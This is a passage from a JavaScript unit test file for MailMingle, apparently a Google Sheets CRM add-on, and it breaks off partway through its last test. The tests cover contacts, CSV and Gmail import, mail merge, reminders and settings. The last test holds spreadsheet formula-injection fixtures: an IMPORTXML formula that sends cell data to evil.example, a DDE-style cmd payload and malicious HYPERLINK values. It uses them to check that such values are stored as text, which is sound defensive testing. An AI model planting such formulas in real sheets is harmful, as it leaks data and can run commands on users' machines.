// Unit tests for MailMingle: setup that keeps data, contacts and IDs, the pipeline board and
// figures, CSV and sheet import, merge fields, single and stage-wide (mail merge) emails with
// quota and address checks, reminders with the daily email, and settings, through the mock.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { fileURLToPath } from 'node:url';
import { createAddonRuntime } from '../tools/gas-mock/index.mjs';

const SRC = fileURLToPath(new URL('../src/', import.meta.url));

function newRuntime(options = {}) {
  const rt = createAddonRuntime(SRC, {
    spreadsheet: { name: 'Clients', sheets: { Notes: [['My notes']] } },
    timeZone: 'Europe/Berlin',
    user: { email: 'owner@studio.example' },
    ...options,
  });
  assert.equal(rt.loadError, null);
  return rt;
}

const rowsOf = (rt, name) => {
  const [headers, ...rows] = rt.values(name);
  return rows.map(row => Object.fromEntries(headers.map((h, i) => [h, row[i]])));
};
const plain = v => JSON.parse(JSON.stringify(v));
const isDate = v => Object.prototype.toString.call(v) === '[object Date]';

function setUp(rt, settings = { senderName: 'Sam Owner', senderCompany: 'Studio North' }) {
  rt.call('runSetup');
  if (settings) rt.call('saveSettings', settings);
}

function addContacts(rt, contacts) {
  return contacts.map(contact => rt.callFromClient('saveContact', contact).contact);
}

const PEOPLE = [
  { name: 'Ana Silva', email: 'ana@acme.example', company: 'Acme', stage: 'Lead', value: '12000', phone: '+1 555 0100' },
  { name: 'Ben Ode', email: 'ben@globex.example', company: 'Globex', stage: 'Proposal Sent', value: '5000' },
  { name: 'Cy Tan', email: '', company: 'Initech', stage: 'Lead', value: '800' },
  { name: 'Di Ray', email: 'di@umbrella.example', company: 'Umbrella', stage: 'Closed Won', value: '7000' },
  { name: 'Ed Lo', email: 'ed@hooli.example', company: 'Hooli', stage: 'Closed Lost', value: '9000' },
];

test('menu: items open the right tab or run the Gmail import; Help describes what really happens', () => {
  const rt = newRuntime();
  const items = rt.open('NONE');
  assert.deepEqual(items.map(i => i.functionName), ['openSidebar', 'showImportContacts', 'importGmailThreadsFromMenu', 'updatePipeline', 'sendFollowUp', 'setupCRMSystem', 'showHelp']);
  assert.ok(rt.hasFunction('importGmailThreads'));
  for (const [fn, tab, importPanel] of [['openSidebar', 'pipeline', 'no'], ['showImportContacts', 'contacts', 'yes'], ['sendFollowUp', 'email', 'no']]) {
    rt.call(fn);
    assert.match(rt.lastUi().html, new RegExp(`INITIAL_TAB = '${tab}'`));
    assert.match(rt.lastUi().html, new RegExp(`SHOW_IMPORT = '${importPanel}'`));
  }
  rt.call('showHelp');
  const help = rt.state.alerts.at(-1).prompt;
  assert.match(help, /CSV file/);
  assert.match(help, /Import Gmail Threads adds the people who wrote to you in Gmail threads you labelled "CRM"/);
  rt.call('updatePipeline');
  assert.match(rt.state.alerts.at(-1).prompt, /not set up/);
  assert.deepEqual(rt.sheetNames(), ['Notes']);
});

test('setup creates the sheets with real templates and no fake contacts, and running it again keeps all data', () => {
  const rt = newRuntime();
  rt.call('setupCRMSystem');
  assert.match(rt.state.alerts.at(-1).prompt, /Created: CRM Contacts, Email Templates, Follow-up Reminders, Sales Pipeline/);
  assert.deepEqual(rt.values('CRM Contacts'), [['Contact ID', 'Name', 'Email', 'Company', 'Phone', 'Pipeline Stage', 'Last Contact Date', 'Last Email Subject', 'Thread ID', 'Notes', 'Lead Source', 'Deal Value', 'Next Action', 'Created Date']]);
  const templates = rowsOf(rt, 'Email Templates');
  assert.deepEqual(templates.map(t => t['Template Name']), ['Initial Contact', 'Proposal Follow-up', 'Check-in']);
  assert.ok(templates.every(t => !/PRODUCT_SERVICE|PROJECT_NAME/.test(t.Body)), 'only merge fields MailMingle fills in');
  assert.equal(rt.values('Sales Pipeline')[1][0], '0 contacts · $0.00');

  rt.call('saveSettings', { senderName: 'Sam Owner' });
  addContacts(rt, PEOPLE.slice(0, 2));
  rt.call('createReminder', 'CON000001', '2030-01-10', 'Call Ana', '');
  rt.call('saveEmailTemplate', { name: 'Mine', subject: 'Hi', body: 'Hello {{FIRST_NAME}}' });
  const before = ['CRM Contacts', 'Email Templates', 'Follow-up Reminders'].map(name => JSON.stringify(rt.values(name)));
  rt.call('setupCRMSystem');
  assert.match(rt.state.alerts.at(-1).prompt, /already there; nothing was changed/);
  assert.deepEqual(['CRM Contacts', 'Email Templates', 'Follow-up Reminders'].map(name => JSON.stringify(rt.values(name))), before);
});

test('contacts reach the sidebar as plain data, also from a v1.0 sheet with dates, IDs and the fake sample pipeline', () => {
  const rt = newRuntime({
    spreadsheet: {
      name: 'Old CRM',
      sheets: {
        'CRM Contacts': [
          ['Contact ID', 'Name', 'Email', 'Company', 'Phone', 'Pipeline Stage', 'Last Contact Date', 'Last Email Subject', 'Thread ID', 'Notes', 'Lead Source', 'Deal Value', 'Next Action', 'Created Date'],
          ['CON001', 'John Smith', 'john@acme.example', 'Acme Corp', "'555-0123", 'Lead', '2024-06-01', 'Initial inquiry', '', 'Enterprise', 'Website', 50000, 'Send proposal', '2024-05-20'],
          ['CON123456', 'Jane Doe', 'jane@techstart.example', 'TechStart', '', 'Contacted', '2024-06-02', '', '', '', 'Referral', 25000, '', '2024-05-21'],
          ['', 'Typed Row', 'typed@x.example', '', '', 'Demo', '', '', '', '', '', '', '', ''],
        ],
        'Sales Pipeline': [['Lead', 'Contacted'], ['Bob Johnson\n(StartupXYZ)\n$15,000', '']],
      },
    },
  });
  assert.deepEqual(newRuntime().callFromClient('getContacts'), { success: true, needsSetup: true, contacts: [] });
  const result = rt.callFromClient('getContacts');
  assert.notEqual(result, null, 'no Date objects reach google.script.run');
  assert.deepEqual(result.contacts.map(c => [c.id, c.name, c.stage, c.lastContact, c.valueText]), [
    ['CON001', 'John Smith', 'Lead', '2024-06-01', '$50,000.00'],
    ['CON123456', 'Jane Doe', 'Contacted', '2024-06-02', '$25,000.00'],
    ['CON123457', 'Typed Row', 'Demo', '', '$0.00'],
  ]);
  assert.equal(rowsOf(rt, 'CRM Contacts')[2]['Contact ID'], 'CON123457', 'a typed row gets an ID above the highest existing one');
  rt.call('updatePipeline');
  const board = rt.values('Sales Pipeline');
  assert.equal(board[2][0], 'John Smith\n(Acme Corp)\n$50,000.00');
  assert.ok(!JSON.stringify(board).includes('Bob Johnson'), 'the fake sample card is gone');
  assert.match(rt.state.alerts.at(-1).prompt, /3 contacts by stage/);
});

test('saveContact validates, refuses duplicates, keeps text as text and gives unique sequential IDs', () => {
  const rt = newRuntime();
  setUp(rt);
  const [ana] = addContacts(rt, [PEOPLE[0]]);
  assert.equal(ana.id, 'CON000001');
  assert.equal(rowsOf(rt, 'CRM Contacts')[0].Phone, '+1 555 0100');
  assert.ok(isDate(rowsOf(rt, 'CRM Contacts')[0]['Created Date']));
  for (let i = 0; i < 30; i++) rt.call('saveContact', { name: `Person ${i}`, email: `p${i}@x.example` });
  const ids = rowsOf(rt, 'CRM Contacts').map(r => r['Contact ID']);
  assert.equal(new Set(ids).size, 31, 'no ID is used twice (the old IDs repeated every 16.7 minutes)');
  assert.equal(ids.at(-1), 'CON000031');

  const invalid = [
    [{ email: 'x@y.example' }, /contact's name/],
    [{ name: 'X', email: 'x@' }, /not a valid email/],
    [{ name: 'X', value: '-1' }, /deal value/],
    [{ name: 'X', stage: 'Qualified' }, /Unknown stage/],
    [{ name: 'Ana 2', email: 'ANA@acme.example' }, /already exists: Ana Silva \(CON000001\)/],
  ];
  for (const [contact, message] of invalid) assert.throws(() => rt.call('saveContact', contact), message);
  const edited = rt.callFromClient('saveContact', { id: ana.id, name: 'Ana Silva', email: 'ana@acme.example', notes: '=HYPERLINK("http://x.example")', stage: 'negotiating', value: '13000' });
  assert.equal(edited.contact.stage, 'Negotiating');
  assert.equal(rowsOf(rt, 'CRM Contacts')[0].Notes, '=HYPERLINK("http://x.example")');
  assert.equal(rowsOf(rt, 'CRM Contacts')[0].Company, 'Acme', 'fields left out keep their value');
  assert.deepEqual(rt.formulas('CRM Contacts'), []);
});

test('pipeline figures count open deals only, and the board sheet follows stage changes', () => {
  const rt = newRuntime();
  setUp(rt);
  addContacts(rt, PEOPLE);
  const stats = rt.callFromClient('getPipelineStats');
  assert.deepEqual([stats.totalContacts, stats.openContacts, stats.openValue, stats.wonValue], [5, 3, 17800, 7000]);
  assert.deepEqual(stats.stages.map(s => [s.name, s.count, s.value]), [['Lead', 2, 12800], ['Contacted', 0, 0], ['Proposal Sent', 1, 5000], ['Negotiating', 0, 0], ['Closed Won', 1, 7000], ['Closed Lost', 1, 9000]]);
  rt.callFromClient('updateContactStage', 'CON000002', 'closed won');
  const board = rt.values('Sales Pipeline');
  assert.deepEqual(board[1], ['2 contacts · $12,800.00', '0 contacts · $0.00', '0 contacts · $0.00', '0 contacts · $0.00', '2 contacts · $12,000.00', '1 contact · $9,000.00']);
  assert.deepEqual(board.slice(2).map(row => row[4]), ['Ben Ode\n(Globex)\n$5,000.00', 'Di Ray\n(Umbrella)\n$7,000.00']);
  assert.throws(() => rt.call('updateContactStage', 'CON000002', 'Won'), /Unknown stage/);
  assert.throws(() => rt.call('updateContactStage', 'CON000099', 'Lead'), /not found/);
  // More cards than the old 10-row limit: everything is shown, nothing stale is left behind.
  for (let i = 0; i < 12; i++) rt.call('saveContact', { name: `Lead ${i}`, email: `lead${i}@x.example` });
  assert.equal(rt.values('Sales Pipeline').filter(row => row[0]).length, 2 + 14);
  rt.call('updateContactStage', 'CON000001', 'Contacted');
  assert.equal(rt.values('Sales Pipeline').filter(row => row[0]).length, 2 + 13);
});

test('CSV import: Google Contacts columns, quoted commas, duplicates, invalid addresses and a preview', () => {
  const rt = newRuntime();
  setUp(rt);
  addContacts(rt, [PEOPLE[0]]);
  const csv = [
    '﻿First Name,Last Name,E-mail 1 - Value,Organization 1 - Name,Phone 1 - Value,Notes',
    ',,,,,',
    'Ana,Silva,ANA@acme.example,Acme,,Already a contact',
    'Ben,Ode,ben@globex.example,"Globex, Inc.",+1 555 0101,"Met at ""Expo"""',
    'Cy,Tan,cy(at)initech,Initech,,',
    ',,nobody@x.example,,,',
    'Di,Ray,di@umbrella.example,Umbrella,,',
    'Di,Ray,di@umbrella.example,Umbrella,,duplicate in file',
    ',,,,,',
  ].join('\r\n');
  const preview = rt.callFromClient('previewContactImport', { type: 'csv', text: csv }, null);
  assert.deepEqual(preview.mapping, { firstName: 0, lastName: 1, email: 2, company: 3, phone: 4, notes: 5 });
  assert.deepEqual([preview.rows, preview.toImport, preview.duplicates, preview.invalid], [6, 2, 2, 2], 'empty rows are ignored');
  assert.deepEqual(preview.problems, ['Row 5: "cy(at)initech" is not a valid email address.', 'Row 6: no name for nobody@x.example.'], 'rows are numbered as in the file');
  assert.deepEqual(preview.preview.map(p => [p.name, p.company]), [['Ben Ode', 'Globex, Inc.'], ['Di Ray', 'Umbrella']]);
  assert.equal(rowsOf(rt, 'CRM Contacts').length, 1, 'the preview writes nothing');

  const result = rt.callFromClient('importContacts', { type: 'csv', text: csv }, preview.mapping);
  assert.deepEqual([result.imported, result.duplicates, result.invalid], [2, 2, 2]);
  const rows = rowsOf(rt, 'CRM Contacts');
  assert.deepEqual(rows.slice(1).map(r => [r['Contact ID'], r.Name, r.Email, r.Company, r.Phone, r.Notes, r['Lead Source'], r['Pipeline Stage']]), [
    ['CON000002', 'Ben Ode', 'ben@globex.example', 'Globex, Inc.', '+1 555 0101', 'Met at "Expo"', 'CSV import', 'Lead'],
    ['CON000003', 'Di Ray', 'di@umbrella.example', 'Umbrella', '', '', 'CSV import', 'Lead'],
  ]);
  assert.equal(rt.callFromClient('importContacts', { type: 'csv', text: csv }, preview.mapping).imported, 0, 'importing again adds nothing');
});

test('CSV import: semicolons, European numbers, stages, a chosen mapping, and import from another sheet', () => {
  const rt = newRuntime();
  setUp(rt);
  const csv = 'Kontakt;Mail;Firma;Status;Wert\nEva Novak;eva@stark.example;Stark;Proposal Sent;1.234,50\nFin Berg;fin@wayne.example;Wayne;irgendwas;€ 800';
  const preview = rt.callFromClient('previewContactImport', { type: 'csv', text: csv }, null);
  assert.equal(preview.headers.length, 5, 'semicolon separator detected');
  assert.deepEqual(preview.mapping, { email: 1, stage: 3 }, 'only headers it knows are matched ("Kontakt" and "Wert" are not)');
  const mapping = { name: 0, email: 1, company: 2, stage: 3, value: 4 };
  const result = rt.callFromClient('importContacts', { type: 'csv', text: csv }, mapping);
  assert.equal(result.imported, 2);
  assert.deepEqual(rowsOf(rt, 'CRM Contacts').map(r => [r.Name, r['Pipeline Stage'], r['Deal Value']]), [['Eva Novak', 'Proposal Sent', 1234.5], ['Fin Berg', 'Lead', 800]]);

  rt.setValues('Leads 2027', [['Full Name', 'Email Address', 'Company', 'Phone'], ['Gia Lu', 'gia@x.example', 'Lu & Co', 5550123], ['Hal Ek', 'hal@x.example', '', '']]);
  assert.deepEqual(rt.callFromClient('getImportSources').sheets, ['Notes', 'Leads 2027']);
  const fromSheet = rt.callFromClient('importContacts', { type: 'sheet', sheetName: 'Leads 2027' }, null);
  assert.equal(fromSheet.imported, 2);
  const gia = rowsOf(rt, 'CRM Contacts').find(r => r.Name === 'Gia Lu');
  assert.deepEqual([gia.Phone, gia['Lead Source']], ['5550123', 'Import: Leads 2027']);
  assert.throws(() => rt.call('importContacts', { type: 'sheet', sheetName: 'CRM Contacts' }, null), /other than MailMingle/);
  assert.throws(() => rt.call('previewContactImport', { type: 'csv', text: 'Name,Email' }, null), /header row and at least one contact/);
  assert.throws(() => rt.call('previewContactImport', { type: 'csv', text: '   ' }, null), /Choose a CSV file/);
  assert.throws(() => rt.call('importContacts', { type: 'csv', text: 'A,B\n1,2' }, { phone: 0 }), /email address or the name/);
});

test('merge fields: every field filled in, fallbacks, unknown fields and a missing sender name are refused', () => {
  const rt = newRuntime();
  setUp(rt, null);
  addContacts(rt, [{ ...PEOPLE[0], nextAction: 'Send pricing' }, { name: 'Okafor', email: 'ok@x.example' }]);
  assert.throws(() => rt.call('previewFollowUpEmail', 'CON000001', 'Hi', 'Regards, {{YOUR_NAME}}'), /Set your name in the Settings tab first/);
  rt.call('saveSettings', { senderName: 'Sam Owner', currency: 'EUR' });
  const email = rt.callFromClient('previewFollowUpEmail', 'CON000001', 'Next steps for {{company_name}}', 'Hi {{FIRST_NAME}} ({{CONTACT_NAME}}, {{EMAIL}}, {{PHONE}}),\n{{STAGE}} · {{DEAL_VALUE}} · {{NEXT_ACTION}}\n{{YOUR_NAME}} {{YOUR_COMPANY|}}');
  assert.equal(email.subject, 'Next steps for Acme');
  assert.equal(email.body, 'Hi Ana (Ana Silva, ana@acme.example, +1 555 0100),\nLead · €12,000.00 · Send pricing\nSam Owner ');
  const bare = rt.callFromClient('previewFollowUpEmail', 'CON000002', 'Hello {{FIRST_NAME|there}}', 'From {{COMPANY_NAME|your team}} to {{LAST_NAME|you}}.');
  assert.deepEqual([bare.subject, bare.body], ['Hello Okafor', 'From your team to you.']);
  assert.throws(() => rt.call('previewFollowUpEmail', 'CON000001', 'About {{PRODUCT_SERVICE}}', 'Hi {{PROJECT_NAME}}'), /Replace or remove \{\{PRODUCT_SERVICE\}\}, \{\{PROJECT_NAME\}\}/);
  assert.throws(() => rt.call('saveEmailTemplate', { name: 'Bad', subject: 'x', body: '{{NICKNAME}}' }), /Unknown merge field \{\{NICKNAME\}\}/);
});

test('sending to one contact uses MailApp with the edited text, updates the contact and logs the email', () => {
  const rt = newRuntime();
  setUp(rt);
  addContacts(rt, PEOPLE.slice(0, 3));
  const template = rt.callFromClient('getEmailTemplates').templates.find(t => t.name === 'Proposal Follow-up');
  const edited = template.body.replace('I hope you are well.', 'Great talking yesterday.');
  const result = rt.callFromClient('sendFollowUpEmail', 'CON000002', template.subject, edited);
  assert.match(result.message, /sent to Ben Ode \(ben@globex\.example\)/);
  const [mail] = rt.state.emails;
  assert.deepEqual([mail.service, mail.to, mail.subject, mail.name], ['MailApp', 'ben@globex.example', 'Following up on our proposal', 'Sam Owner']);
  assert.match(mail.body, /^Hi Ben,\n\nGreat talking yesterday\./, 'the edited message is sent, not the stored template');
  assert.match(mail.body, /proposal we sent for Globex\./);
  const ben = rowsOf(rt, 'CRM Contacts')[1];
  assert.ok(isDate(ben['Last Contact Date']));
  assert.equal(ben['Last Email Subject'], 'Following up on our proposal');
  assert.deepEqual(rowsOf(rt, 'Email Log').map(r => [r['Contact ID'], r.To, r.Status]), [['CON000002', 'ben@globex.example', 'Sent']]);

  assert.throws(() => rt.call('sendFollowUpEmail', 'CON000003', 'Hi', 'Hello'), /no valid email address/);
  assert.throws(() => rt.call('sendFollowUpEmail', 'CON000001', '', 'Hello'), /Enter a subject/);
  const noQuota = newRuntime({ mailQuota: 0 });
  setUp(noQuota);
  addContacts(noQuota, [PEOPLE[0]]);
  assert.throws(() => noQuota.call('sendFollowUpEmail', 'CON000001', 'Hi', 'Hello'), /quota/);
  assert.equal(rt.state.emails.length + noQuota.state.emails.length, 1);
  assert.ok(rt.state.emails.every(m => m.service === 'MailApp'));
});

test('mail merge to a stage: personalized emails, invalid and duplicate addresses skipped, quota respected, resumable', () => {
  const rt = newRuntime({ mailQuota: 2 });
  setUp(rt);
  addContacts(rt, [
    { name: 'Ana Silva', email: 'ana@acme.example', company: 'Acme', stage: 'Lead' },
    { name: 'Cy Tan', email: '', company: 'Initech', stage: 'Lead' },
    { name: 'Bo Kim', email: 'bo@kim.example', stage: 'Lead' },
    { name: 'Cara Moe', email: 'cara@moe.example', company: 'Moe', stage: 'Lead' },
    { name: 'Ben Ode', email: 'ben@globex.example', stage: 'Proposal Sent' },
  ]);
  // A duplicate address typed into the sheet by hand.
  rt.eval(`SpreadsheetApp.getActive().getSheetByName('CRM Contacts').appendRow(['', 'Ana Again', 'ANA@acme.example', '', '', 'Lead'])`);
  const subject = 'Quick question for {{COMPANY_NAME|you}}';
  const body = 'Hi {{FIRST_NAME|there}},\n\nDo you have 10 minutes this week?\n\n{{YOUR_NAME}}';
  const preview = rt.callFromClient('previewBulkFollowUp', 'Lead', subject, body);
  assert.deepEqual([preview.recipients, preview.alreadySent, preview.quota], [3, 0, 2]);
  assert.deepEqual(preview.invalid, ['Cy Tan (no email)']);
  assert.deepEqual(preview.sample, { to: 'ana@acme.example', subject: 'Quick question for Acme', body: 'Hi Ana,\n\nDo you have 10 minutes this week?\n\nSam Owner' });

  const first = rt.callFromClient('sendBulkFollowUp', 'Lead', subject, body);
  assert.deepEqual([first.sent, first.failed, first.invalid, first.remaining], [2, 0, 1, 1]);
  assert.match(first.message, /1 not sent yet/);
  assert.deepEqual(rt.state.emails.map(m => [m.to, m.subject]), [['ana@acme.example', 'Quick question for Acme'], ['bo@kim.example', 'Quick question for you']]);
  assert.match(rt.state.emails[1].body, /^Hi Bo,/);

  rt.env.mailQuota = 5; // the next day
  const second = rt.callFromClient('sendBulkFollowUp', 'Lead', subject, body);
  assert.deepEqual([second.sent, second.alreadySent, second.remaining], [1, 2, 0]);
  assert.equal(rt.state.emails[2].to, 'cara@moe.example');
  assert.throws(() => rt.call('sendBulkFollowUp', 'Lead', subject, body), /already received an email with this subject today/);
  assert.equal(rowsOf(rt, 'Email Log').length, 3);
  assert.throws(() => rt.call('sendBulkFollowUp', 'Somewhere', subject, body), /Unknown stage/);
  assert.throws(() => rt.call('sendBulkFollowUp', 'Lead', 'New offer', 'Hi {{FIRSTNAME}}'), /Replace or remove \{\{FIRSTNAME\}\}/);
});

test('mail merge sends at most 100 emails per run and continues with the rest', () => {
  const rt = newRuntime({ mailQuota: 500 });
  setUp(rt);
  const header = rt.values('CRM Contacts')[0];
  const rows = Array.from({ length: 105 }, (_, i) => header.map(h => ({ 'Contact ID': `CON${String(i + 1).padStart(6, '0')}`, Name: `Person ${i + 1}`, Email: `person${i + 1}@x.example`, 'Pipeline Stage': 'Contacted' })[h] ?? ''));
  rt.setValues('CRM Contacts', [header, ...rows]);
  const first = rt.callFromClient('sendBulkFollowUp', 'Contacted', 'Checking in', 'Hi {{FIRST_NAME}}');
  assert.deepEqual([first.sent, first.remaining], [100, 5]);
  const second = rt.callFromClient('sendBulkFollowUp', '', 'Checking in', 'Hi {{FIRST_NAME}}');
  assert.deepEqual([second.sent, second.alreadySent, second.remaining], [5, 100, 0]);
  assert.equal(new Set(rt.state.emails.map(m => m.to)).size, 105, 'nobody got the email twice');
});

test('reminders: created with the contact, sorted with overdue and due-today flags, done; daily email trigger', () => {
  const rt = newRuntime();
  setUp(rt);
  addContacts(rt, PEOPLE.slice(0, 2));
  const today = rt.callFromClient('getSidebarData').today;
  rt.callFromClient('createReminder', 'CON000002', '2099-01-05', 'Send contract', '');
  rt.callFromClient('createReminder', 'CON000001', '2020-03-01', 'Call Ana back', 'About pricing');
  rt.callFromClient('createReminder', '', today, 'Update the forecast', '');
  assert.throws(() => rt.call('createReminder', '', '2024-02-30', 'X', ''), /valid reminder date/);
  assert.throws(() => rt.call('createReminder', '', '2024-02-10', '  ', ''), /what to do/);
  assert.throws(() => rt.call('createReminder', 'CON000099', '2024-02-10', 'X', ''), /not found/);
  const { reminders } = rt.callFromClient('getReminders');
  assert.deepEqual(reminders.map(r => [r.id, r.contactName, r.overdue, r.dueToday]), [
    ['REM000002', 'Ana Silva', true, false],
    ['REM000003', '', false, true],
    ['REM000001', 'Ben Ode', false, false],
  ]);
  assert.ok(isDate(rowsOf(rt, 'Follow-up Reminders')[0]['Reminder Date']));

  const on = rt.callFromClient('setReminderDigest', true);
  assert.deepEqual(on.digest, { enabled: true, owner: 'owner@studio.example' });
  assert.equal(rt.state.triggers.length, 1);
  assert.equal(rt.state.triggers[0].getHandlerFunction(), 'sendReminderDigest');
  assert.equal(rt.state.triggers[0]._spec.tz, 'Europe/Berlin', 'the trigger runs in the spreadsheet time zone, not the manifest time zone');
  assert.equal(rt.state.triggers[0]._spec.atHour, 7);
  const savedId = rt.eval("PropertiesService.getUserProperties().getProperty('mailmingle.digestTrigger.' + SpreadsheetApp.getActiveSpreadsheet().getId())");
  assert.equal(savedId, rt.state.triggers[0].getUniqueId(), 'the trigger ID is saved per user and spreadsheet');
  rt.call('setReminderDigest', true);
  assert.equal(rt.state.triggers.length, 1, 'turning it on again replaces the trigger');
  const digest = rt.call('sendReminderDigest');
  assert.deepEqual({ ...digest }, { sent: true, due: 2 });
  const [mail] = rt.state.emails;
  assert.equal(mail.to, 'owner@studio.example');
  assert.equal(mail.subject, 'MailMingle: 2 follow-ups due');
  assert.match(mail.body, /2020-03-01 \(overdue\): Call Ana back - Ana Silva\n {2}About pricing/);
  assert.doesNotMatch(mail.body, /Send contract/);

  rt.callFromClient('completeReminder', 'REM000002');
  rt.callFromClient('completeReminder', 'REM000003');
  assert.deepEqual(rt.callFromClient('getReminders').reminders.map(r => r.id), ['REM000001']);
  assert.equal(rt.call('sendReminderDigest').sent, false, 'no email when nothing is due');
  rt.call('setReminderDigest', false);
  assert.equal(rt.state.triggers.length, 0);
  assert.equal(rt.eval("PropertiesService.getUserProperties().getProperty('mailmingle.digestTrigger.' + SpreadsheetApp.getActiveSpreadsheet().getId())"), null, 'the saved trigger ID is removed');
});

test('settings: name, company and currency are stored, validated and used; a foreign sheet is left alone', () => {
  const rt = newRuntime();
  setUp(rt, null);
  addContacts(rt, [PEOPLE[1]]);
  const saved = rt.callFromClient('saveSettings', { senderName: 'Sam Owner', senderCompany: 'Studio North', currency: 'gbp' });
  assert.deepEqual([saved.settings.currency, saved.settings.currencySymbol], ['GBP', '£']);
  assert.equal(rt.callFromClient('getContacts').contacts[0].valueText, '£5,000.00');
  assert.equal(rt.values('Sales Pipeline')[2][2], 'Ben Ode\n(Globex)\n£5,000.00');
  assert.throws(() => rt.call('saveSettings', { currency: 'XYZ' }), /listed currencies/);
  assert.equal(rt.callFromClient('previewFollowUpEmail', 'CON000001', 'Hi', 'Thanks, {{YOUR_NAME}} at {{YOUR_COMPANY}}').body, 'Thanks, Sam Owner at Studio North');

  const foreign = newRuntime({ spreadsheet: { name: 'X', sheets: { 'CRM Contacts': [['Client', 'Phone'], ['Zed', '123']] } } });
  assert.throws(() => foreign.call('getContacts'), /does not look like a MailMingle sheet/);
  assert.deepEqual(foreign.values('CRM Contacts'), [['Client', 'Phone'], ['Zed', 123]]);
});

// ---------------------------------------------------------------------------
// Gmail import (the owner's feature). The mock's GmailApp has no mailbox, so the tests put a small
// fake mailbox in its place inside the add-on's context.
// ---------------------------------------------------------------------------

function installGmail(rt, { labels = ['CRM'], threads = [], aliases = [] } = {}) {
  rt.eval(`(function () {
    var data = ${JSON.stringify({ labels, threads, aliases })};
    var calls = { getThreads: [], getMessagesForThreads: 0 };
    function toMessage(m) { return { getFrom: function () { return m.from; }, getDate: function () { return new Date(m.date); } }; }
    function toThread(t) { return { getId: function () { return t.id; }, getFirstMessageSubject: function () { return t.subject; }, getMessages: function () { return t.messages.map(toMessage); } }; }
    var label = { getThreads: function (start, max) { calls.getThreads.push([start, max]); return data.threads.slice(start, start + max).map(toThread); } };
    globalThis.__gmailCalls = calls;
    globalThis.GmailApp = {
      getUserLabelByName: function (name) { return data.labels.indexOf(name) >= 0 ? label : null; },
      getMessagesForThreads: function (threads) { calls.getMessagesForThreads++; return threads.map(function (t) { return t.getMessages(); }); },
      getAliases: function () { return data.aliases; },
    };
  })()`);
}

const thread = (id, subject, ...messages) => ({ id, subject, messages: messages.map(([from, date]) => ({ from, date })) });

test('Gmail import: adds the people who wrote to you once each, with their latest message, and never overwrites contacts', () => {
  const rt = newRuntime();
  setUp(rt);
  addContacts(rt, [{ name: 'Ben Ode', email: 'ben@globex.example', company: 'Globex' }]);
  installGmail(rt, {
    aliases: ['sales@studio.example'],
    threads: [
      thread('t-newest', 'Pricing question', ['"Ana Silva" <ANA@Acme.example>', '2026-03-01T10:00:00Z'], ['Sam Owner <owner@studio.example>', '2026-03-01T12:00:00Z'], ['Ana S. <ana@acme.example>', '2026-03-02T23:30:00Z']),
      thread('t-known', 'Contract', ['Ben Ode <ben@globex.example>', '2026-02-01T09:00:00Z'], ['Ben Ode <ben@globex.example>', '2026-02-02T09:00:00Z'], ['Ben Ode <ben@globex.example>', '2026-02-03T09:00:00Z']),
      thread('t-free', 'Hello', ['carol@gmail.com', '2026-01-15T08:00:00Z'], ['Studio Sales <sales@studio.example>', '2026-01-15T09:00:00Z']),
      thread('t-bad', 'Weird', ['undisclosed-recipients', '2026-01-10T08:00:00Z']),
    ],
  });
  const result = rt.callFromClient('importGmailThreads');
  assert.notEqual(result, null, 'the result reaches google.script.run as plain data');
  assert.equal(result.success, true);
  assert.deepEqual([result.imported, result.skipped, result.threadsScanned, result.truncated], [2, 1, 4, false]);
  assert.match(result.message, /2 new contact\(s\) imported from 4 labelled thread\(s\)\. 1 sender\(s\) were already in the CRM\./, 'a known sender counts once, not once per message');

  const rows = rowsOf(rt, 'CRM Contacts');
  assert.deepEqual(rows.map(r => r['Contact ID']), ['CON000001', 'CON000002', 'CON000003']);
  const ana = rows[1];
  assert.deepEqual([ana.Name, ana.Email, ana.Company, ana['Pipeline Stage'], ana['Lead Source'], ana['Thread ID'], ana['Last Email Subject']], ['Ana S.', 'ana@acme.example', 'acme.example', 'Lead', 'Gmail', 't-newest', 'Pricing question']);
  assert.equal(ana['Last Contact Date'].toISOString(), '2026-03-02T23:00:00.000Z', 'the date of the latest message, as a day in the spreadsheet time zone (Berlin: 3 March)');
  const carol = rows[2];
  assert.deepEqual([carol.Name, carol.Company], ['carol@gmail.com', ''], 'no company is guessed for free mail hosts; the address is the name when there is none');
  assert.equal(rows[0].Company, 'Globex', 'the existing contact was not touched');
  assert.equal(rows[0]['Thread ID'], '');
  assert.equal(rt.state.emails.length, 0);

  const again = rt.callFromClient('importGmailThreads');
  assert.deepEqual([again.imported, again.skipped], [0, 3]);
  assert.equal(rt.values('CRM Contacts').length, 4);
  assert.equal(rt.values('Sales Pipeline')[1][0], '3 contacts · $0.00', 'the board shows the imported contacts in Lead');
});

test('Gmail import: errors are friendly, the menu item confirms first, and nothing is written when cancelled', () => {
  const rt = newRuntime();
  installGmail(rt, { labels: [] });
  const missing = rt.callFromClient('importGmailThreads');
  assert.equal(missing.success, false);
  assert.match(missing.error, /No Gmail label named "CRM" was found/);
  assert.ok(!rt.sheetNames().includes('CRM Contacts'), 'nothing is created when the label is missing');

  const cancelled = newRuntime({ uiResponses: { alert: 'NO' } });
  installGmail(cancelled, { threads: [thread('t1', 'Hi', ['Ana <ana@acme.example>', '2026-03-01T10:00:00Z'])] });
  assert.deepEqual({ ...cancelled.call('importGmailThreadsFromMenu') }, { success: false, message: 'Import cancelled' });
  assert.ok(!cancelled.sheetNames().includes('CRM Contacts'));
  assert.deepEqual(plain(cancelled.eval('__gmailCalls.getThreads')), []);

  const yes = newRuntime({ uiResponses: { alert: 'YES' } });
  installGmail(yes, { threads: [thread('t1', 'Hi', ['Ana <ana@acme.example>', '2026-03-01T10:00:00Z'])] });
  assert.equal(yes.call('importGmailThreadsFromMenu').imported, 1, 'the menu item sets MailMingle up when needed');
  assert.match(yes.state.alerts.at(-1).prompt, /1 new contact\(s\) imported from 1 labelled thread/);
  assert.equal(yes.state.alerts.at(-1).title, 'Import Complete');
  const noLabel = newRuntime({ uiResponses: { alert: 'YES' } });
  noLabel.call('importGmailThreadsFromMenu');
  assert.equal(noLabel.state.alerts.at(-1).title, 'Import Error');
  assert.match(noLabel.state.alerts.at(-1).prompt, /No Gmail label named "CRM"/);
});

test('Gmail import: names and subjects that look like formulas are stored as text', () => {
  const rt = newRuntime();
  setUp(rt);
  installGmail(rt, {
    threads: [
      thread('t1', '=IMPORTXML("https://evil.example/?x="&A1,"//a")', ['"=HYPERLINK(\\"https://evil.example\\",\\"Click\\")" <eve@evil.example>', '2026-03-01T10:00:00Z']),
      thread('t2', "+cmd|'/c calc'!A0", ['"@SUM(1+1)" <mal@evil.example>', '2026-03-01T11:00:00Z']),
